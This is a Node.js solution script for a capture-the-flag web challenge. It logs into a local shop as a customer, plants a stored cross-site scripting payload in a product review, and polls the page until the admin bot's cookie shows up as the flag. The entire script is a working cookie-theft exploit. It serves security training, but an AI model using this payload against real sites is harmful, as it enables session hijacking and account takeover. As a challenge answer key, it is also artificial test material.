#!/usr/bin/env node
// Challenge 8 - Poisoned Review: stored XSS in product reviews, steal the admin bot's cookie.
// Posts a review whose script sends document.cookie back to the shop, then waits for the admin
// bot to trigger it and reads the stolen flag from the reviews.
// Usage: node solutions/08-poisoned-review.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';
const PRODUCT = 4;

const form = (path, body, cookie) => fetch(`${BASE}${path}`, {
  method: 'POST',
  redirect: 'manual',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded', ...(cookie ? { Cookie: cookie } : {}) },
  body: new URLSearchParams(body),
});

(async () => {
  // Log in as a normal customer so we are allowed to post a review.
  const login = await form('/login', { username: 'bob', password: 'B0b-the-builder', next: '/' });
  const cookie = login.headers.getSetCookie().find((c) => c.startsWith('cm.sid=')).split(';')[0];

  // Plant the stored XSS: the script posts the admin's cookie back as a review.
  const payload = `<script>fetch('/products/${PRODUCT}/reviews',{method:'POST',`
    + "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
    + "body:'rating=5&comment='+encodeURIComponent(document.cookie)})</script>";
  await form(`/products/${PRODUCT}/reviews`, { rating: '5', comment: payload }, cookie);

  // The admin bot reads new reviews about once a minute; poll for the stolen cookie.
  for (let i = 0; i < 40; i++) {
    const page = await (await fetch(`${BASE}/products/${PRODUCT}`)).text();
    const found = page.match(/CMCTF\{st0r3d[^}]*\}/);
    if (found) { console.log(found[0]); return; }
    await new Promise((r) => setTimeout(r, 3000));
  }
  throw new Error('flag not captured (is the admin bot running?)');
})().catch((e) => { console.error(e.message); process.exit(1); });
